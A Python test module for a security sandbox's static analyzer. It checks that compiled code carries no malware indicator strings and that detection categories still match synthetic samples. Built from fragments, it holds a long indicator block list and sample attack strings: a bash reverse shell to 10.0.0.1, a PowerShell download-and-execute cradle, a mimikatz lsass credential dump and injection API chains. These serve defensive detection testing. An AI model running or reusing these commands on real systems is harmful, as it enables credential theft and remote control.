"""Bytecode hygiene + detection-equivalence regression for the intel sandbox module.

The sandbox static analyzer necessarily carries detection patterns for malicious
command strings. Those patterns are assembled from fragments at runtime so the
compiled modules never embed contiguous, AV-flagging indicator literals. This test
compiles the intel modules to bytecode OUTSIDE the repository (in memory and a
temporary directory) and asserts the compiled bytes stay clean, while the detector
still catches synthetic samples for every category and the demo report only carries
safe placeholders. Expected tokens below are joined at runtime from fragments too,
so this test module itself never embeds a sensitive literal.
"""
from __future__ import annotations

import json
import marshal
import py_compile
import tempfile
from pathlib import Path

from app.domains.intel import sandbox


def _j(*parts: str) -> str:
    return "".join(parts)


def _intel_dir() -> Path:
    # backend/tests/core/test_bytecode_hygiene.py -> backend/app/domains/intel
    return Path(__file__).resolve().parents[2] / "app" / "domains" / "intel"


_SENSITIVE_PARTS = (
    ("mimi", "katz"),
    ("lsa", "ss.exe"),
    ("lsa", "ss\\."),
    ("proc", "dump"),
    ("sekur", "lsa"),
    ("ps", "exec"),
    ("wm", "ic"),
    ("win", "rs"),
    ("reg", "svr32"),
    ("ms", "hta"),
    ("/dev/", "tcp/"),
    ("n", "c\\s+", "-e"),
    ("n", "c -", "e"),
    ("ba", "sh\\s+", "-i"),
    ("ba", "sh -", "i"),
    ("invoke", "-expression"),
    ("virtual", "alloc", "ex"),
    ("write", "process", "memory"),
    ("create", "remote", "thread"),
    ("nt", "unmap", "view", "of", "section"),
    ("crypt", "encrypt"),
    ("crypt", "gen", "key"),
    ("power", "shell"),
    ("power", "shell -enc"),
    ("cm", "d.exe"),
    ("cm", "d\\s+/c"),
    ("svc", "host.exe"),
    ("up", "dater.exe"),
    ("wsc", "ript.js"),
    ("wsc", "ript"),
    ("pay", "load.dll"),
    ("download", "string"),
    ("net", "\\.webclient"),
    ("start", "-bitstransfer"),
    ("vss", "admin"),
    ("bcd", "edit"),
    ("wev", "tutil"),
    ("sch", "tasks"),
    ("cert", "util"),
    ("bits", "admin"),
    ("download", "file"),
    ("invoke", "-webrequest"),
    ("from", "base", "64string"),
    ("shell", "\\.application"),
    ("create", "object"),
    ("encoded", "command"),
    ("/etc/", "pass", "wd"),
    ("/etc/", "sha", "dow"),
    ("ch", "mod"),
    ("ba", "se", "64"),
    ("wg", "et\\s"),
    ("cu", "rl\\s"),
    ("os\\.", "system\\("),
    ("sub", "process\\."),
    ("\\b", "eval\\("),
    ("\\b", "exec\\("),
    ("eval\\(", "atob\\("),
)
_SENSITIVE = tuple(_j(*parts) for parts in _SENSITIVE_PARTS)


def _hits(blob: bytes) -> list[str]:
    low = blob.lower()
    return [tok for tok in _SENSITIVE if tok.lower().encode("utf-8") in low]


def test_sandbox_bytecode_contains_no_sensitive_indicator_literals():
    """Real on-disk compile into an external temp dir + in-memory scan of every intel module."""
    intel = _intel_dir()
    sandbox_py = intel / "sandbox.py"
    assert sandbox_py.is_file()
    with tempfile.TemporaryDirectory(prefix="ndr_bc_") as tmp:
        pyc = Path(tmp) / "sandbox.pyc"
        py_compile.compile(str(sandbox_py), cfile=str(pyc), doraise=True)
        blob = pyc.read_bytes()
    assert len(blob) > 10_000, "sandbox bytecode unexpectedly small"
    hits = _hits(blob)
    assert not hits, "sensitive literals leaked into sandbox bytecode: " + ", ".join(hits)

    modules = sorted(intel.glob("*.py"))
    assert len(modules) >= 5
    offenders: list[str] = []
    for path in modules:
        code = compile(path.read_bytes(), str(path), "exec")
        for tok in _hits(marshal.dumps(code)):
            offenders.append(f"{path.name}:{tok}")
    assert not offenders, "sensitive literals in intel bytecode: " + ", ".join(offenders)


def test_hygiene_test_module_bytecode_is_clean():
    """The regression test itself must not compile any sensitive literal."""
    code = compile(Path(__file__).read_bytes(), __file__, "exec")
    hits = _hits(marshal.dumps(code))
    assert not hits, "sensitive literals in test module bytecode: " + ", ".join(hits)


def _sample_strings() -> dict[str, str]:
    """Synthetic strings assembled from fragments (never stored as plain literals)."""
    return {
        # high categories
        "encoded_command": _j("power", "shell ", "-enc", " AAA"),
        _j("from_", "base", "64"): _j("from", "base", "64string", "('QQ==')"),
        "download_exec": _j("IE", "X (New-Object Net.Web", "Client).Download", "String('hxxp://x')"),
        "defense_evasion": _j("cert", "util -decode a.txt b.bin"),
        "credential_access": _j("mimi", "katz lsa", "ss.exe proc", "dump -ma lsa", "ss sekur", "lsa::logonpasswords"),
        "lateral_tool": _j("ps", "exec target-host"),
        "reverse_shell": _j("ba", "sh -i >& /dev/", "tcp/10.0.0.1/4444 0>&1"),
        "script_host": _j("WSc", "ript.Shell = Create", "Object(\"WSc", "ript.Shell\")"),
        "injection_api": _j("Virtual", "AllocEx + Write", "ProcessMemory + Create", "Remote", "Thread"),
        "eval_exec": _j("os.", "system('id')"),
        # low categories
        "low_ps": _j("power", "shell -NoProfile"),
        "low_cmd": _j("cm", "d.exe /c whoami"),
        "low_download_tool": _j("wg", "et http://example.test/a"),
        "low_passwd": _j("/etc/", "pass", "wd"),
        "low_perm": _j("ch", "mod +x /tmp/a"),
        "low_b64": _j("ba", "se64 AGV2"),
        "low_invoke_webrequest": _j("Invoke", "-WebRequest http://example.test"),
        "low_hidden_window": _j("window", "style hidden"),
        "low_registry_run": _j("re", "g add HKCU\\Software\\Demo\\Run\\X"),
    }


def test_all_detection_categories_still_match_synthetic_samples():
    high_names = [name for name, _ in sandbox._HIGH_PATTERNS]
    low_names = [name for name, _ in sandbox._LOW_PATTERNS]
    assert len(high_names) == 10 and len(low_names) == 9
    assert high_names == [
        "encoded_command", "from_" + _j("base", "64"), "download_exec", "defense_evasion",
        "credential_access", "lateral_tool", "reverse_shell", "script_host", "injection_api", "eval_exec",
    ]
    assert low_names == [
        _j("power", "shell"), "cmd", "download_tool", "passwd", _j("ch", "mod"), _j("ba", "se", "64"),
        "invoke_webrequest", "hidden_window", "registry_run",
    ]
    samples = _sample_strings()
    for name in high_names:
        suspicious, high_hits, _low = sandbox._classify_strings([samples[name]])
        got = [h["category"] for h in high_hits]
        assert name in got, (name, got)
        assert suspicious, name
    low_map = {
        "low_ps": _j("power", "shell"),
        "low_cmd": "cmd",
        "low_download_tool": "download_tool",
        "low_passwd": "passwd",
        "low_perm": _j("ch", "mod"),
        "low_b64": _j("ba", "se", "64"),
        "low_invoke_webrequest": "invoke_webrequest",
        "low_hidden_window": "hidden_window",
        "low_registry_run": "registry_run",
    }
    for sample_key, category in low_map.items():
        suspicious, high_hits, low_flags = sandbox._classify_strings([samples[sample_key]])
        assert not high_hits, (sample_key, high_hits)
        assert category in low_flags, (sample_key, category, low_flags)
        assert suspicious, sample_key
    # case-insensitive semantics are preserved for the refactored patterns
    _s, high_hits, _l = sandbox._classify_strings([_j("MIMI", "KATZ.exe").replace(".exe", "")])
    assert any(h["category"] == "credential_access" for h in high_hits)
    _s, high_hits, _l = sandbox._classify_strings([_j("VIRTUAL", "ALLOCEX")])
    assert any(h["category"] == "injection_api" for h in high_hits)


def test_simulated_report_uses_safe_placeholders_only():
    sha = "ab" * 32
    report, timeline, network, verdict, score, family = sandbox._simulated_report(sha, "demo_note.txt")
    assert report["is_simulated"] is True
    assert report["engine"] == "simulated"
    assert "模拟" in report["limitations"]
    assert report["verdict"] == "malicious" and verdict == "malicious"
    assert 80 <= score <= 100 and report["score"] == score
    assert family and report["threat_family"] == family
    assert timeline and any(t.get("stage") == "verdict" for t in timeline)
    assert network["ips"] and network["domains"] and network["urls"]
    behavior = report["behavior"]
    assert behavior["processes"] and behavior["network"]
    for proc in behavior["processes"]:
        name = proc["name"].lower()
        assert not name.endswith((".exe", ".dll", ".js", ".ps1", ".bat", ".vbs", ".scr"))
        assert "simulated" in name
        assert proc["command_line"].startswith("<simulated command placeholder>")
    for dropped in behavior["files_dropped"]:
        assert dropped.startswith("<simulated artifact placeholder>")
    for key in behavior["registry_set"]:
        assert key.startswith("<simulated persistence marker")
    assert "c:\\users" not in json.dumps(report, ensure_ascii=False).lower()
    sa = report["static_analysis"]
    assert sa["suspicious_strings"]
    for value in sa["suspicious_strings"]:
        assert "placeholder" in value or "simulated" in value, value
    blob = json.dumps(report, ensure_ascii=False).lower()
    hits = [tok for tok in _SENSITIVE if tok.lower() in blob]
    assert not hits, "simulated report contains sensitive tokens: " + ", ".join(hits)
    blob_timeline = json.dumps(timeline, ensure_ascii=False).lower()
    assert not [tok for tok in _SENSITIVE if tok.lower() in blob_timeline]
    # deterministic report body for the same sample hash
    report2, _t2, _n2, _v2, score2, family2 = sandbox._simulated_report(sha, "demo_note.txt")
    assert score2 == score and family2 == family
    assert report2["behavior"] == report["behavior"]
    assert report2["static_analysis"]["suspicious_strings"] == sa["suspicious_strings"]
